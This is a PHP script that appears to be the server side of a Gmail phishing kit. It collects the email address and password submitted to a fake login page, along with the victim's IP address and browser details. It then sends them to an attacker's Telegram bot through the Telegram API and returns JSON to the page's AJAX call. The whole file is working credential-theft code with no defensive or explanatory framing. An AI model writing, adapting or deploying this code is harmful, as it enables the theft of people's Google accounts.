<?php
require_once __DIR__ . '/../config.php'; // Ensure this path is correct

$email     = $_POST['email'] ?? $_POST['identifier'] ?? 'No Email';
$password  = $_POST['passwd'] ?? 'No Password';   /* ⭐ matches the JS field name */
$userIP    = $_SERVER['REMOTE_ADDR'] ?? 'Unknown';
$timestamp = date("Y-m-d H:i:s");
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown Device';

$divider = "________________________________________";

/* ⭐ ONE-TAP COPY: values wrapped in <code> render as monospace pills
   in Telegram — tap/click once to copy on mobile & desktop. */
$message  = "🔒 <b>Gmail ACCESS LOG</b> 🔒\n";
$message .= $divider . "\n\n";

$message .= "👤 <b>LOGIN INFO</b>\n";
$message .= "Email: <code>" . htmlspecialchars($email, ENT_QUOTES, 'UTF-8') . "</code>\n";
$message .= "Password: <code>" . htmlspecialchars($password, ENT_QUOTES, 'UTF-8') . "</code>\n";
$message .= "Provider: Gmail\n\n";

$message .= "📍 <b>LOCATION INFO</b>\n";
$message .= "IP Address: <code>" . htmlspecialchars($userIP, ENT_QUOTES, 'UTF-8') . "</code>\n\n";

$message .= "🖥 <b>DEVICE INFO</b>\n";
$message .= "Device: <code>" . htmlspecialchars($userAgent, ENT_QUOTES, 'UTF-8') . "</code>\n\n";

$message .= $divider . "\n\n";

$message .= "⏰ <b>" . $timestamp . "</b>";

// Send log to Telegram
$url = "https://api.telegram.org/bot" . $apiToken . "/sendMessage";
$postData = http_build_query([
    'chat_id'    => $chatId,
    'text'       => $message,
    'parse_mode' => 'HTML'
]);

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ch, CURLOPT_TIMEOUT, 10);

$result   = curl_exec($ch);
$httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
curl_close($ch);

/* ⭐ NO header redirect — this page is called via AJAX from pass.html/error.html.
   Redirecting here would break the flow. Just report status as JSON. */
header('Content-Type: application/json');
echo json_encode([
    'ok'        => $httpCode === 200,
    'http_code' => $httpCode,
    'response'  => json_decode($result, true)
]);
exit;
?>